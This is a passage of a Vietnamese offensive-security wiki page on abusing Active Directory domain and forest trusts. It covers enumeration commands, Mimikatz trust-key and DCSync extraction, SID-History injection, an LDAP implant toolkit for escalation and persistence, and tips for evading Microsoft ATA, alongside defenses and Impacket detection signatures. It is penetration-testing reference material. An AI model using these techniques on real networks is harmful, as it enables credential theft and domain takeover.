- **Mối quan hệ tin cậy gốc cây**: Các mối quan hệ này được tự động thiết lập giữa miền gốc của rừng và một gốc cây mới được thêm vào. Dù không thường gặp, mối quan hệ tin cậy gốc cây rất quan trọng khi thêm cây miền mới vào rừng, giúp chúng duy trì tên miền riêng và bảo đảm tính bắc cầu hai chiều. Bạn có thể tìm thêm thông tin trong [hướng dẫn của Microsoft](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>).
- **Mối quan hệ tin cậy giữa các rừng**: Đây là mối quan hệ tin cậy bắc cầu hai chiều giữa hai miền gốc rừng, đồng thời áp dụng lọc SID để tăng cường bảo mật.
- **Mối quan hệ tin cậy MIT**: Các mối quan hệ này được thiết lập với những miền Kerberos không chạy Windows và [tuân thủ RFC4120](https://tools.ietf.org/html/rfc4120). Mối quan hệ tin cậy MIT chuyên biệt hơn và phù hợp với các môi trường cần tích hợp với những hệ thống dựa trên Kerberos bên ngoài hệ sinh thái Windows.

#### <span class="translation-source-anchor" id="other-differences-in-trusting-relationships"></span>Những khác biệt khác trong **các mối quan hệ tin cậy**

- Mối quan hệ tin cậy cũng có thể là **bắc cầu** (A tin cậy B, B tin cậy C, vậy A tin cậy C) hoặc **không bắc cầu**.
- Có thể thiết lập mối quan hệ tin cậy dưới dạng **tin cậy hai chiều** (hai bên tin cậy lẫn nhau) hoặc **tin cậy một chiều** (chỉ một bên tin cậy bên kia).

### <span class="translation-source-anchor" id="attack-path"></span>Đường tấn công

1. **Liệt kê** các mối quan hệ tin cậy
2. Kiểm tra xem có **principal bảo mật** nào (người dùng/nhóm/máy tính) có **quyền truy cập** vào tài nguyên của **miền khác** hay không, chẳng hạn thông qua các mục ACE hoặc tư cách thành viên trong nhóm của miền kia. Tìm **các mối quan hệ giữa các miền** (có lẽ đây là lý do tạo lập quan hệ tin cậy).
   1. Trong trường hợp này, Kerberoast cũng có thể là một lựa chọn khác.
3. **Xâm nhập** các **tài khoản** có thể **di chuyển ngang** qua các miền.

Kẻ tấn công có thể truy cập tài nguyên trong miền khác thông qua ba cơ chế chính:

- **Tư cách thành viên nhóm cục bộ**: Principal có thể được thêm vào các nhóm cục bộ trên máy, chẳng hạn như nhóm “Administrators” trên máy chủ, qua đó có quyền kiểm soát đáng kể đối với máy đó.
- **Tư cách thành viên nhóm trong miền bên ngoài**: Principal cũng có thể là thành viên của các nhóm trong miền bên ngoài. Tuy nhiên, hiệu quả của phương thức này phụ thuộc vào bản chất của mối quan hệ tin cậy và phạm vi của nhóm.
- **Danh sách kiểm soát truy cập (ACL)**: Principal có thể được chỉ định trong **ACL**, đặc biệt là trong các thực thể thuộc **ACE** bên trong **DACL**, qua đó cấp quyền truy cập vào các tài nguyên cụ thể. Đối với những ai muốn tìm hiểu sâu hơn về cơ chế của ACL, DACL và ACE, sách trắng có tiêu đề “[An ACE Up The Sleeve](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)” là một tài liệu vô cùng hữu ích.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="find-external-usersgroups-with-permissions"></span>Tìm người dùng/nhóm bên ngoài có quyền

Bạn có thể kiểm tra **`CN=<user_SID>,CN=ForeignSecurityPrincipals,DC=domain,DC=com`** để tìm các principal bảo mật bên ngoài trong miền. Đây sẽ là người dùng/nhóm từ **miền/rừng bên ngoài**.

Bạn có thể kiểm tra điều này trong **Bloodhound** hoặc bằng powerview:

```powershell
# Get users that are i groups outside of the current domain
Get-DomainForeignUser

# Get groups inside a domain with users our
Get-DomainForeignGroupMember
```

### <span class="translation-source-anchor" id="child-to-parent-forest-privilege-escalation"></span>Leo thang đặc quyền từ miền con lên miền cha trong rừng

```bash
# From PowerView
Get-DomainTrust

SourceName      : sub.domain.local    --> current domain
TargetName      : domain.local        --> foreign domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : WITHIN_FOREST       --> WITHIN_FOREST: Both in the same forest
TrustDirection  : Bidirectional       --> Trust direction (2ways in this case)
WhenCreated     : 2/19/2021 1:28:00 PM
WhenChanged     : 2/19/2021 1:28:00 PM
```

Các cách khác để liệt kê mối quan hệ tin cậy giữa các miền:

```bash
# Get DCs
nltest /dsgetdc:<DOMAIN>

# Get all domain trusts
nltest /domain_trusts /all_trusts /v

# Get all trust of a domain
nltest /dclist:sub.domain.local
nltest /server:dc.sub.domain.local /domain_trusts /all_trusts
```

> [!WARNING]
> Có **2 khóa tin cậy**, một khóa cho _Child --> Parent_ và một khóa khác cho _Parent_ --> _Child_.\
> Bạn có thể lấy khóa được miền hiện tại sử dụng bằng cách:
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
> Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\mcorp$"'
> ```

#### <span class="translation-source-anchor" id="sid-history-injection"></span>Chèn SID-History

Leo thang lên quyền quản trị viên doanh nghiệp tại miền con/cha bằng cách lạm dụng mối quan hệ tin cậy thông qua việc chèn SID-History:


{{#ref}}
sid-history-injection.md
{{#endref}}

#### <span class="translation-source-anchor" id="exploit-writeable-configuration-nc"></span>Khai thác NC Configuration có thể ghi

Điều quan trọng là phải hiểu cách khai thác Configuration Naming Context (NC). Configuration NC đóng vai trò là kho lưu trữ trung tâm cho dữ liệu cấu hình trên toàn bộ một forest trong môi trường Active Directory (AD). Dữ liệu này được sao chép đến mọi Bộ điều khiển miền (DC) trong rừng, trong đó các DC có thể ghi duy trì một bản sao có thể ghi của Configuration NC. Để khai thác điều này, cần có **đặc quyền SYSTEM trên một DC**, tốt nhất là DC miền con.

**Liên kết GPO với site DC gốc**

Bộ chứa Sites của Configuration NC chứa thông tin về các site của tất cả máy tính đã tham gia miền trong rừng AD. Khi có đặc quyền SYSTEM trên bất kỳ DC nào, kẻ tấn công có thể liên kết GPO với các site DC gốc. Hành động này có thể làm tổn hại miền gốc bằng cách thao túng các chính sách được áp dụng cho những site này.

Để tìm hiểu chuyên sâu, bạn có thể tham khảo nghiên cứu về [Vượt qua bộ lọc SID](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4).<sup>[[12]](#references)</sup> Để thực hiện quy trình liên kết site một cách thực tế từ DC con, hãy xem [liên kết GPO site xuyên miền](acl-persistence-abuse/#cross-domain-site-gpo-linking-from-a-child-dc).

**Chiếm quyền bất kỳ gMSA nào trong rừng**

Một hướng tấn công là nhắm vào các gMSA có đặc quyền trong miền. Khóa gốc KDS, thiết yếu để tính mật khẩu của gMSA, được lưu trong Configuration NC. Với đặc quyền SYSTEM trên bất kỳ DC nào, kẻ tấn công có thể truy cập khóa gốc KDS và tính mật khẩu của mọi gMSA trong toàn rừng.

Có thể tìm thấy phân tích chi tiết và hướng dẫn từng bước tại:


{{#ref}}
golden-dmsa-gmsa.md
{{#endref}}

Tấn công MSA được ủy quyền bổ sung (BadSuccessor – lạm dụng các thuộc tính di trú):


{{#ref}}
badsuccessor-dmsa-migration-abuse.md
{{#endref}}

Nghiên cứu bên ngoài bổ sung: [Tấn công tin cậy Golden gMSA](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5).<sup>[[13]](#references)</sup>

**Tấn công thay đổi lược đồ**

Phương pháp này đòi hỏi sự kiên nhẫn, chờ các đối tượng AD mới có đặc quyền được tạo. Với đặc quyền SYSTEM, kẻ tấn công có thể sửa đổi Lược đồ AD để cấp cho bất kỳ người dùng nào toàn quyền kiểm soát mọi lớp. Điều này có thể dẫn đến việc truy cập và kiểm soát trái phép các đối tượng AD mới được tạo.

Bạn có thể đọc thêm về [Tấn công tin cậy bằng cách thay đổi lược đồ](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6).<sup>[[14]](#references)</sup>

**Từ DA lên EA bằng ADCS ESC5**

Lỗ hổng ADCS ESC5 nhắm vào quyền kiểm soát các đối tượng Cơ sở hạ tầng khóa công khai (PKI) để tạo mẫu chứng chỉ cho phép xác thực với tư cách bất kỳ người dùng nào trong rừng. Vì các đối tượng PKI nằm trong Configuration NC, việc chiếm quyền một DC miền con có thể ghi sẽ cho phép thực hiện các cuộc tấn công ESC5.

Bạn có thể đọc thêm chi tiết về nội dung này trong [Từ DA lên EA bằng ESC5](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/).<sup>[[15]](#references)</sup> Trong các trường hợp không có ADCS, kẻ tấn công có thể thiết lập các thành phần cần thiết, như được trình bày trong [Nâng quyền từ Quản trị viên miền con lên Quản trị viên doanh nghiệp](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/).<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="external-forest-domain---one-way-inbound-or-bidirectional"></span>Miền rừng bên ngoài - Một chiều (đến) hoặc hai chiều

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM
```

Trong kịch bản này, **miền của bạn được một miền bên ngoài tin cậy** , qua đó bạn có **các quyền chưa xác định** đối với miền đó. Bạn cần tìm hiểu **những principal nào trong miền của bạn có quyền truy cập nào đối với miền bên ngoài** , rồi thử khai thác:


{{#ref}}
external-forest-domain-oneway-inbound.md
{{#endref}}

### <span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>Miền rừng bên ngoài - Một chiều (đi)

```bash
Get-DomainTrust -Domain current.local

SourceName      : current.local   --> Current domain
TargetName      : external.local  --> Destination domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound        --> Outbound trust
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM
```

Trong tình huống này, **miền của bạn** đang **tin cậy** các **đặc quyền** của principal thuộc **các miền khác**.

Tuy nhiên, khi một **miền được miền tin cậy tin cậy** , miền được tin cậy **tạo một người dùng** có **tên dễ đoán** và dùng **mật khẩu tin cậy**. Điều này có nghĩa là có thể **truy cập một người dùng thuộc miền tin cậy để xâm nhập vào miền được tin cậy** , liệt kê thông tin trong đó và tìm cách nâng thêm đặc quyền:


{{#ref}}
external-forest-domain-one-way-outbound.md
{{#endref}}

Một cách khác để chiếm quyền miền được tin cậy là tìm một [**liên kết tin cậy SQL**](abusing-ad-mssql.md#mssql-trusted-links) được tạo theo **hướng ngược lại** với hướng tin cậy giữa hai miền (điều này không phổ biến lắm).

Một cách khác để xâm phạm miền đáng tin cậy là chờ trên một máy mà **người dùng từ miền đáng tin cậy có thể truy cập** để đăng nhập qua **RDP**. Sau đó, kẻ tấn công có thể chèn mã vào tiến trình phiên RDP và từ đó **truy cập miền gốc của nạn nhân** .\
Hơn nữa, nếu **nạn nhân đã gắn ổ cứng của mình**, từ tiến trình **phiên RDP** , kẻ tấn công có thể lưu **cửa hậu** vào **thư mục khởi động của ổ cứng**. Kỹ thuật này được gọi là **RDPInception.**


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="domain-trust-abuse-mitigation"></span>Biện pháp giảm thiểu lạm dụng tin cậy miền

### <span class="translation-source-anchor" id="sid-filtering"></span>**Lọc SID:**

- Rủi ro từ các cuộc tấn công khai thác thuộc tính lịch sử SID qua các quan hệ tin cậy giữa các forest được giảm thiểu bằng Lọc SID, tính năng được bật mặc định trên mọi quan hệ tin cậy liên forest. Điều này dựa trên giả định rằng các quan hệ tin cậy trong forest là an toàn, xem forest chứ không phải miền là ranh giới bảo mật, theo quan điểm của Microsoft.
- Tuy nhiên, có một vấn đề: lọc SID có thể làm gián đoạn ứng dụng và quyền truy cập của người dùng, khiến đôi khi tính năng này bị vô hiệu hóa.

### <span class="translation-source-anchor" id="selective-authentication"></span>**Xác thực có chọn lọc:**

- Đối với các quan hệ tin cậy liên forest, sử dụng Xác thực có chọn lọc đảm bảo người dùng từ hai forest không được xác thực tự động. Thay vào đó, người dùng cần được cấp quyền rõ ràng để truy cập các miền và máy chủ trong miền hoặc forest tin cậy.
- Cần lưu ý rằng các biện pháp này không bảo vệ khỏi việc khai thác Ngữ cảnh đặt tên Cấu hình có thể ghi (NC) hoặc các cuộc tấn công vào tài khoản tin cậy.

[**Tìm hiểu thêm về quan hệ tin cậy miền trên ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="ldap-based-ad-abuse-from-on-host-implants"></span>Lạm dụng AD dựa trên LDAP từ implant trên máy chủ

[Bộ sưu tập LDAP BOF](https://github.com/P0142/LDAP-Bof-Collection) triển khai lại các nguyên thủy LDAP kiểu bloodyAD dưới dạng Beacon Object File x64, chạy hoàn toàn bên trong implant trên máy chủ (ví dụ: Adaptix C2). Người vận hành biên dịch gói bằng `git clone https://github.com/P0142/ldap-bof-collection.git && cd ldap-bof-collection && make`, tải `ldap.axs`, rồi gọi `ldap <subcommand>` từ beacon. Toàn bộ lưu lượng sử dụng ngữ cảnh bảo mật của phiên đăng nhập hiện tại qua LDAP (389) với tính năng ký/mã hóa hoặc LDAPS (636) với cơ chế tự động tin cậy chứng chỉ, do đó không cần proxy socks hay tạo dấu vết trên đĩa.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="implant-side-ldap-enumeration"></span>Liệt kê LDAP phía implant

- `get-users`, `get-computers`, `get-groups`, `get-usergroups` và `get-groupmembers` phân giải tên ngắn/đường dẫn OU thành DN đầy đủ rồi xuất các đối tượng tương ứng.
- `get-object`, `get-attribute` và `get-domaininfo` truy xuất các thuộc tính tùy ý (bao gồm bộ mô tả bảo mật) cùng siêu dữ liệu forest/miền từ `rootDSE`.
- `get-uac`, `get-spn`, `get-delegation` và `get-rbcd` hiển thị trực tiếp từ LDAP các mục tiêu có thể bị tấn công bằng kỹ thuật roasting, thiết lập ủy quyền và bộ mô tả [Ủy quyền bị ràng buộc dựa trên tài nguyên](resource-based-constrained-delegation.md) hiện có.
- `get-acl` và `get-writable --detailed` phân tích DACL để liệt kê các bên được ủy quyền, quyền (GenericAll/WriteDACL/WriteOwner/ghi thuộc tính) và kế thừa, qua đó nhanh chóng xác định mục tiêu leo thang đặc quyền qua ACL.

```powershell
ldap get-users --ldaps
ldap get-computers -ou "OU=Servers,DC=corp,DC=local"
ldap get-writable --detailed
ldap get-acl "CN=Tier0,OU=Admins,DC=corp,DC=local"
```

### <span class="translation-source-anchor" id="ldap-write-primitives-for-escalation--persistence"></span>Các nguyên thủy ghi LDAP để leo thang đặc quyền và duy trì quyền truy cập

- Các BOF tạo đối tượng (`add-user`, `add-computer`, `add-group`, `add-ou`) cho phép người vận hành tạo sẵn các principal mới hoặc tài khoản máy ở bất cứ đâu có quyền trên OU. `add-groupmember`, `set-password`, `add-attribute` và `set-attribute` chiếm quyền kiểm soát trực tiếp các mục tiêu khi phát hiện quyền ghi thuộc tính.
- Các lệnh tập trung vào ACL như `add-ace`, `set-owner`, `add-genericall`, `add-genericwrite` và `add-dcsync` biến quyền WriteDACL/WriteOwner trên bất kỳ đối tượng AD nào thành khả năng đặt lại mật khẩu, kiểm soát thành viên nhóm, hoặc quyền sao chép DCSync mà không để lại dấu vết PowerShell/ADSI. Các lệnh `remove-*` tương ứng sẽ dọn dẹp các ACE đã chèn.

### <span class="translation-source-anchor" id="delegation-roasting-and-kerberos-abuse"></span>Ủy quyền, roasting và lạm dụng Kerberos

- `add-spn`/`set-spn` lập tức khiến người dùng bị xâm phạm có thể bị Kerberoast; `add-asreproastable` (chuyển đổi UAC) đánh dấu tài khoản để bị AS-REP roasting mà không cần đụng đến mật khẩu.
- Các macro ủy quyền (`add-delegation`, `set-delegation`, `add-constrained`, `add-unconstrained`, `add-rbcd`) sửa đổi `msDS-AllowedToDelegateTo`, cờ UAC hoặc `msDS-AllowedToActOnBehalfOfOtherIdentity` từ beacon, cho phép triển khai các đường tấn công ủy quyền có giới hạn/không giới hạn/RBCD và loại bỏ nhu cầu dùng PowerShell từ xa hoặc RSAT.

### <span class="translation-source-anchor" id="sidhistory-injection-ou-relocation-and-attack-surface-shaping"></span>Tiêm sidHistory, di chuyển OU và định hình bề mặt tấn công

- `add-sidhistory` tiêm SID đặc quyền vào lịch sử SID của một principal được kiểm soát (xem [Tiêm SID-History](sid-history-injection.md)), tạo khả năng kế thừa quyền truy cập một cách kín đáo hoàn toàn qua LDAP/LDAPS.
- `move-object` thay đổi DN/OU của máy tính hoặc người dùng, cho phép kẻ tấn công đưa tài sản vào phạm vi quyền được ủy quyền trước khi dùng `set-password`, `add-groupmember` hoặc `add-spn`. Xem [Di chuyển OU và quyền được kế thừa](acl-persistence-abuse/#moving-an-object-into-inherited-ou-permissions) để biết về quyền di chuyển và các bước kiểm tra kế thừa.
- Các lệnh xóa có phạm vi giới hạn chặt chẽ (`remove-attribute`, `remove-delegation`, `remove-rbcd`, `remove-uac`, `remove-groupmember`, v.v.) cho phép nhanh chóng hoàn tác sau khi người vận hành thu thập thông tin xác thực hoặc thiết lập cơ chế duy trì truy cập, giảm thiểu dấu vết đo từ xa.

## <span class="translation-source-anchor" id="ad---azure--azure---ad"></span>AD -> Azure và Azure -> AD


{{#ref}}
https://cloud.hacktricks.wiki/en/pentesting-cloud/azure-security/az-lateral-movement-cloud-on-prem/azure-ad-connect-hybrid-identity/index.html
{{#endref}}

## <span class="translation-source-anchor" id="some-general-defenses"></span>Một số biện pháp phòng vệ chung

[**Tìm hiểu thêm về cách bảo vệ thông tin xác thực tại đây.**](../stealing-credentials/credentials-protections.md)

### <span class="translation-source-anchor" id="defensive-measures-for-credential-protection"></span>**Biện pháp phòng vệ để bảo vệ thông tin xác thực**

- **Hạn chế đối với Quản trị viên miền**: Khuyến nghị chỉ cho phép Quản trị viên miền đăng nhập vào Bộ điều khiển miền, tránh sử dụng tài khoản của họ trên các máy chủ khác.
- **Đặc quyền của tài khoản dịch vụ**: Không nên chạy dịch vụ với đặc quyền Quản trị viên miền (DA) để duy trì bảo mật.
- **Giới hạn thời gian đặc quyền**: Với các tác vụ cần đặc quyền DA, cần giới hạn thời gian sử dụng. Có thể thực hiện việc này bằng cách: `Add-ADGroupMember -Identity ‘Domain Admins’ -Members newDA -MemberTimeToLive (New-TimeSpan -Minutes 20)`
- **Giảm thiểu nguy cơ chuyển tiếp LDAP**: Kiểm tra Event ID 2889/3074/3075, sau đó bắt buộc bật ký LDAP và liên kết kênh LDAPS trên DC/máy khách để chặn các nỗ lực MITM/chuyển tiếp LDAP.

{{#ref}}
ldap-signing-and-channel-binding.md
{{#endref}}

### <span class="translation-source-anchor" id="protocol-level-fingerprinting-of-impacket-activity"></span>Nhận dạng hoạt động Impacket ở cấp giao thức

Nếu muốn phát hiện các chiến thuật phổ biến nhằm vào AD, **đừng chỉ dựa vào các dấu vết do người vận hành kiểm soát** như tệp nhị phân đã đổi tên, tên dịch vụ, tệp batch tạm thời hoặc đường dẫn đầu ra. Lập đường cơ sở về cách các máy khách Windows hợp lệ tạo lưu lượng [Kerberos](kerberos-authentication.md), [NTLM](../ntlm/README.md), SMB, LDAP, DCE/RPC và WMI, sau đó tìm các **đặc điểm khác thường trong cách triển khai** vẫn tồn tại ngay cả sau khi người vận hành chỉnh sửa `psexec.py`, `wmiexec.py`, `dcomexec.py`, `atexec.py` hoặc `ntlmrelayx.py`.<sup>[[8]](#references)</sup>

- **Các dấu hiệu độc lập có độ tin cậy cao** (sau khi đối chiếu với đường cơ sở của chính bạn):
  - DCE/RPC đã xác thực sử dụng `auth_context_id = 79231 + ctx_id`
  - Phần đệm xác thực DCE/RPC được điền bằng `0xff`
  - Các kết nối LDAP Kerberos đặt `AP-REQ` Kerberos thô trực tiếp vào `mechToken` của SPNEGO
  - Các yêu cầu thương lượng SMB2/3 có giá trị `ClientGuid` trông giống ASCII
  - WMI `IWbemLevel1Login::NTLMLogin` sử dụng không gian tên không theo chuẩn `//./root/cimv2`
  - Các giá trị nonce Kerberos được mã hóa cứng
- **Phù hợp hơn khi dùng làm đặc trưng tương quan/chấm điểm**:
  - Danh sách etype Kerberos thưa hoặc bị trùng lặp, `PA-DATA` bất thường/thiếu, hoặc thứ tự etype trong TGS-REQ khác với Windows nguyên bản
  - Thông điệp NTLM Type 1 thiếu thông tin phiên bản hoặc thông điệp Type 3 có tên máy chủ null
  - NTLMSSP thô được truyền qua DCE/RPC thay vì SPNEGO, thiếu phần xác minh cuối DCE/RPC, hoặc OID SPNEGO/Kerberos không khớp
  - Nhiều đặc điểm trong số này xuất hiện từ cùng một máy chủ/người dùng/phiên/khoảng thời gian sẽ đáng tin hơn nhiều so với bất kỳ trường yếu đơn lẻ nào
- **Dùng để bổ sung thông tin, không dùng làm cảnh báo độc lập**:
  - Tên tệp mặc định, đường dẫn đầu ra, tên dịch vụ ngẫu nhiên, tên tệp batch tạm thời, tên tài khoản máy tính mặc định và các chuỗi HTTP/WebDAV/RDP/MSSQL đặc thù của công cụ
  - Người vận hành dễ dàng thay đổi các yếu tố này, vì vậy tốt nhất nên dùng chúng để giải thích lý do một cụm liên giao thức đáng ngờ
- **Lưu ý vận hành**:
  - Một số tín hiệu này yêu cầu lưu lượng đã giải mã, phân tích cú pháp [PCAP/Zeek](../../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/README.md), ETW hoặc khả năng quan sát phía dịch vụ
  - Kiểm tra với máy khách Samba/Linux, thiết bị chuyên dụng và phần mềm cũ trước khi chuyển thành cảnh báo
  - Nâng cấp phát hiện từ bổ sung thông tin -> săn tìm -> cảnh báo khi bạn ngày càng tin tưởng vào đường cơ sở

### <span class="translation-source-anchor" id="implementing-deception-techniques"></span>**Triển khai kỹ thuật đánh lừa**

- Triển khai kỹ thuật đánh lừa bao gồm việc đặt bẫy, chẳng hạn như người dùng hoặc máy tính mồi nhử, với các đặc điểm như mật khẩu không hết hạn hoặc được đánh dấu là Đáng tin cậy cho Ủy quyền. Cách tiếp cận chi tiết bao gồm tạo người dùng có quyền cụ thể hoặc thêm họ vào các nhóm có đặc quyền cao.<sup>[[2]](#references)</sup>
- Một ví dụ thực tế là sử dụng các công cụ như: `Create-DecoyUser -UserFirstName user -UserLastName manager-uncommon -Password Pass@123 | DeployUserDeception -UserFlag PasswordNeverExpires -GUID d07da11f-8a3d-42b6-b0aa-76c962be719a -Verbose`
- Bạn có thể tìm hiểu thêm về cách triển khai kỹ thuật đánh lừa tại [Deploy-Deception trên GitHub](https://github.com/samratashok/Deploy-Deception).

### <span class="translation-source-anchor" id="identifying-deception"></span>**Nhận diện kỹ thuật đánh lừa**

- **Đối với đối tượng người dùng**: Các dấu hiệu đáng ngờ bao gồm ObjectSID khác thường, đăng nhập không thường xuyên, ngày tạo và số lần nhập sai mật khẩu thấp.
- **Các dấu hiệu chung**: So sánh thuộc tính của các đối tượng mồi nhử tiềm năng với đối tượng thật có thể phát hiện sự không nhất quán. Các công cụ như [HoneypotBuster](https://github.com/JavelinNetworks/HoneypotBuster) có thể hỗ trợ nhận diện những hành vi đánh lừa như vậy.

### <span class="translation-source-anchor" id="bypassing-detection-systems"></span>**Vượt qua hệ thống phát hiện**

- **Bỏ qua phát hiện của Microsoft ATA**:
  - **Liệt kê người dùng**: Tránh liệt kê phiên trên Bộ điều khiển miền để ngăn ATA phát hiện.
  - **Mạo danh bằng vé**: Sử dụng khóa **aes** để tạo vé giúp tránh bị phát hiện bằng cách không hạ cấp xuống NTLM.
  - **Tấn công DCSync**: Nên thực hiện từ một máy không phải Bộ điều khiển miền để tránh ATA phát hiện, vì thực hiện trực tiếp từ Bộ điều khiển miền sẽ kích hoạt cảnh báo.

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Hướng dẫn tấn công các mối quan hệ tin cậy miền](https://blog.harmj0y.net/redteaming/a-guide-to-attacking-domain-trusts/)
- [2] [Giả mạo mối quan hệ tin cậy để đánh lừa trong Active Directory](https://www.labofapenetrationtester.com/2018/10/deploy-deception.html)
- [3] [Từ Quản trị viên miền đến Quản trị viên doanh nghiệp](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)
- [4] [Bộ sưu tập LDAP BOF – Bộ công cụ LDAP trong bộ nhớ để khai thác Active Directory](https://github.com/P0142/LDAP-Bof-Collection)
- [5] [TrustedSec – Holy Shuck! Biến mã băm NTLM thành danh sách từ](https://trustedsec.com/blog/holy-shuck-weaponizing-ntlm-hashes-as-a-wordlist)
- [6] [Barbhack 2025 CTF (NetExec AD Lab) – Cướp biển](https://0xdf.gitlab.io/2026/01/29/barbhack-2025-ctf.html)
- [7] [Hashcat](https://github.com/hashcat/hashcat)
- [8] [ThatTotallyRealMyth/Impacket-IoCs – Mổ xẻ Impacket](https://github.com/ThatTotallyRealMyth/Impacket-IoCs)
- [9] [rub-softsec/onelogon - Onelogon: Chiếm quyền tài khoản Active Directory thông qua Netlogon](https://github.com/rub-softsec/onelogon)
- [10] [Microsoft - Cách quản lý các thay đổi trong kết nối kênh bảo mật Netlogon liên quan đến CVE-2020-1472](https://support.microsoft.com/en-us/topic/how-to-manage-the-changes-in-netlogon-secure-channel-connections-associated-with-cve-2020-1472-f7e8cc17-0309-1d6a-304e-5ba73cd1a11e)
- [11] [Hành trình khám phá các giao diện Null Session và MS-RPC bị lãng quên](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)
- [12] [Bộ lọc SID có phải là ranh giới bảo mật giữa các miền không? (Phần 4) - Nghiên cứu cách vượt qua bộ lọc SID](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [13] [Bộ lọc SID có phải là ranh giới bảo mật giữa các miền không? (Phần 5) - Tấn công mối quan hệ tin cậy bằng GMSA vàng - từ miền con lên miền cha](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5)
- [14] [Bộ lọc SID có phải là ranh giới bảo mật giữa các miền không? (Phần 6) - Tấn công mối quan hệ tin cậy bằng thay đổi lược đồ - từ miền con lên miền cha](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6)
- [15] [Từ DA lên EA bằng ESC5](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/)
- [16] [Nâng quyền từ quản trị viên miền con lên quản trị viên doanh nghiệp trong 5 phút bằng cách lợi dụng AD CS, phần tiếp theo](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/)
- [17] [Một ACE giấu trong tay áo: Thiết kế cửa hậu DACL cho Active Directory](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)
- [18] [Mã nguồn mô-đun pre2k của NetExec](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/pre2k.py)
- [19] [Microsoft ADSchema - thuộc tính msDS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [20] [0xdf - HTB Cướp biển](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)
{{#include ../../banners/hacktricks-training.md}}
